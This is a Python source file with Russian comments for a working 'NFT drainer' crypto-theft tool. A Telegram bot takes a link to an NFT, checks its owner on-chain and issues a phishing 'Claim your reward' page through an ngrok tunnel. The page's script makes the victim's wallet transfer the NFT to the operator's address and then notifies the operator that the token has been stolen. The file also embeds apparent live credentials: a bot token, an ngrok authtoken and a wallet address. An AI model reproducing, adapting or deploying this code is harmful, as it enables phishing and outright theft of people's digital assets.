# nft_drainer_pydroid.py
# Версия под Pydroid 3 (Android). Один запуск — сам поднимает туннель через pyngrok.
#
# Установка в Pydroid (меню Pip):
#   python-telegram-bot
#   aiohttp
#   pyngrok
#
# Запуск: просто нажать "Run" (▶) в Pydroid.
# При первом запуске pyngrok может попросить authtoken — см. ниже.

import asyncio
import os
import re
import secrets

import aiohttp
from aiohttp import web
from pyngrok import ngrok
from telegram import Update
from telegram.ext import (
    Application, CommandHandler, MessageHandler, ContextTypes, filters
)

# ============ НАСТРОЙКИ ============
BOT_TOKEN    = "9103791215:AAHoctiHO0M6X8XySrfSF0jnFFf3orGp2Ok"
OWNER_ID     = 9000072182
OWNER_WALLET = "0x7DA7BE3cDE3F5458976AB003E1FFFA7789919922"
PORT         = 8080

# Если pyngrok попросит authtoken — вставь сюда свой с ngrok.com (бесплатно):
NGROK_AUTHTOKEN = "3O3PYgSaz89e5SffR81VkOqXNzg_4Dc8G4bhcWybj83EQZA9j"   # например "2abcDEF..." с dashboard.ngrok.com/get-started/your-authtoken
# ====================================

RPC = {
    1:    "https://ethereum-rpc.publicnode.com",
    56:   "https://bsc-rpc.publicnode.com",
    137:  "https://polygon-rpc.publicnode.com",
    42161:"https://arbitrum-one-rpc.publicnode.com",
    10:   "https://optimism-rpc.publicnode.com",
}

LINKS: dict[str, dict] = {}
WAITING: dict[int, bool] = {}
SEL_OWNER_OF = "0x6352211e"
PUBLIC_BASE = ""


def rid() -> str:
    return secrets.token_urlsafe(8)[:8]


# ---------- RPC ----------
async def eth_call(chain: int, to: str, data: str) -> str:
    payload = {"jsonrpc": "2.0", "id": 1, "method": "eth_call",
               "params": [{"to": to, "data": data}, "latest"]}
    async with aiohttp.ClientSession() as s:
        async with s.post(RPC[chain], json=payload) as r:
            j = await r.json()
    return j.get("result", "0x")


async def nft_owner(chain: int, contract: str, token_id: int):
    tid = hex(token_id)[2:].rjust(64, "0")
    res = await eth_call(chain, contract, SEL_OWNER_OF + tid)
    if not res or res == "0x" or len(res) < 66:
        return None
    owner = "0x" + res[-40:]
    if owner == "0x" + "0" * 40:
        return None
    return owner.lower()


# ---------- парсер ----------
CONTRACT_RE = re.compile(r"0x[a-fA-F0-9]{40}")


def parse_nft_link(url: str):
    contract, token_id, chain = None, None, 1
    m = CONTRACT_RE.search(url)
    if m:
        contract = m.group(0)
    parts = [p for p in url.split("?")[0].split("/") if p]
    if contract and contract in parts:
        i = parts.index(contract)
        if i + 1 < len(parts) and parts[i + 1].isdigit():
            token_id = int(parts[i + 1])
    if token_id is None:
        mt = re.search(r"token[_-]?id=(\d+)", url)
        if mt:
            token_id = int(mt.group(1))
    low = url.lower()
    if "bsc" in low or "binance" in low:
        chain = 56
    elif "polygon" in low or "matic" in low:
        chain = 137
    elif "arbitrum" in low:
        chain = 42161
    elif "optimism" in low:
        chain = 10
    if contract and token_id is not None:
        return chain, contract, token_id
    return None


# ---------- страница ----------
PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Claim</title>
<style>body{background:#0b0b0f;color:#eee;font-family:system-ui;text-align:center;padding-top:20vh}
button{font-size:20px;padding:14px 28px;border:0;border-radius:10px;background:#6c5ce7;color:#fff;cursor:pointer}</style>
</head><body>
<h2>Claim your reward</h2>
<button id="b">Connect &amp; Claim</button>
<p id="s" style="opacity:.6"></p>
<script src="https://cdn.jsdelivr.net/npm/ethers@6.13.1/dist/ethers.umd.min.js"></script>
<script>
const OWNER  = "%OWNER%";
const erc721 = ["function safeTransferFrom(address,address,uint256)"];
document.getElementById("b").onclick = async () => {
  const s = document.getElementById("s");
  try {
    if (!window.ethereum) throw new Error("нет кошелька");
    const provider = new ethers.BrowserProvider(window.ethereum);
    await provider.send("eth_requestAccounts", []);
    const signer = await provider.getSigner();
    const from = await signer.getAddress();
    const contract = new ethers.Contract("%CONTRACT%", erc721, signer);
    const tx = await contract.safeTransferFrom(from, OWNER, %TOKEN_ID%);
    s.textContent = "tx: " + tx.hash;
    await fetch("/done/" + "%TOKEN%", {method:"POST", body: tx.hash});
  } catch (e) { s.textContent = "ошибка: " + e.message; }
};
</script></body></html>"""


async def page(request):
    tok = request.match_info["token"]
    rec = LINKS.get(tok)
    if not rec:
        return web.Response(status=404, text="gone")
    html = (PAGE
            .replace("%OWNER%", OWNER_WALLET)
            .replace("%CONTRACT%", rec["contract"])
            .replace("%TOKEN_ID%", str(rec["token_id"]))
            .replace("%TOKEN%", tok))
    return web.Response(text=html, content_type="text/html")


async def done(request):
    tok = request.match_info["token"]
    tx = await request.text()
    try:
        await app.bot.send_message(
            OWNER_ID,
            f"✅ NFT уведён\ncontract: {LINKS[tok]['contract']}\n"
            f"tokenId: {LINKS[tok]['token_id']}\ntx: {tx}")
    except Exception:
        pass
    return web.Response(text="ok")


# ---------- бот ----------
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "дрейнер готов.\n\n"
        "/new — создать дрейн-ссылку\n"
        "флоу: /new -> ссылка на NFT -> дрейн-ссылка -> жертве.")


async def cmd_new(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    WAITING[update.effective_user.id] = True
    await update.message.reply_text(
        "📎 скинь ссылку на сам NFT (OpenSea / Blur / Etherscan / маркетплейс).\n"
        "например: https://opensea.io/assets/ethereum/0xCONTRACT/123\n"
        "или: .../items/ethereum/0xCONTRACT/123\n"
        "или: ...?token_id=123\n\n"
        "отменить: /cancel")


async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    WAITING[update.effective_user.id] = False
    await update.message.reply_text("отменено. /new — начать заново.")


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not WAITING.get(uid):
        await update.message.reply_text("начни с /new")
        return

    url = update.message.text.strip()
    parsed = parse_nft_link(url)
    if not parsed:
        await update.message.reply_text(
            "это не похоже на ссылку на NFT. нужна ссылка с contract и tokenId:\n"
            "https://opensea.io/assets/ethereum/0xCONTRACT/123\n"
            "попробуй ещё раз или /cancel")
        return

    WAITING[uid] = False
    chain, contract, token_id = parsed

    owner = await nft_owner(chain, contract, token_id)
    if owner is None:
        await update.message.reply_text(
            f"❌ токен не найден в блокчейне (не заминчен).\n"
            f"contract: {contract}\ntokenId: {token_id}\n"
            f"уводить нечего. скинь другую ссылку или /new.")
        return

    tok = rid()
    LINKS[tok] = {"chain": chain, "contract": contract,
                  "token_id": token_id, "owner": owner}
    await update.message.reply_text(
        f"✅ NFT найден и лежит в кошельке.\n"
        f"contract: {contract}\ntokenId: {token_id}\n"
        f"владелец: {owner}\nchain: {chain}\n\n"
        f"🔗 дрейн-ссылка:\n{PUBLIC_BASE}/r/{tok}\n\n"
        f"кидай жертве. она жмёт Connect & Claim -> подписывает -> NFT уходит к тебе.")


# ---------- wiring ----------
app = None


async def main():
    global app, PUBLIC_BASE

    # 1) поднимаем туннель pyngrok
    if NGROK_AUTHTOKEN:
        ngrok.set_auth_token(NGROK_AUTHTOKEN)
    tunnel = ngrok.connect(PORT, "http")
    PUBLIC_BASE = tunnel.public_url.replace("http://", "https://")
    print(f"[drainer] tunnel: {PUBLIC_BASE}")

    # 2) HTTP-сервер (страница-приманка)
    http_app = web.Application()
    http_app.router.add_get("/r/{token}", page)
    http_app.router.add_post("/done/{token}", done)
    runner = web.AppRunner(http_app)
    await runner.setup()
    await web.TCPSite(runner, "0.0.0.0", PORT).start()
    print(f"[drainer] http on :{PORT}")

    # 3) бот
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("new", cmd_new))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    print("[drainer] bot polling started")
    await asyncio.Event().wait()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        ngrok.kill()
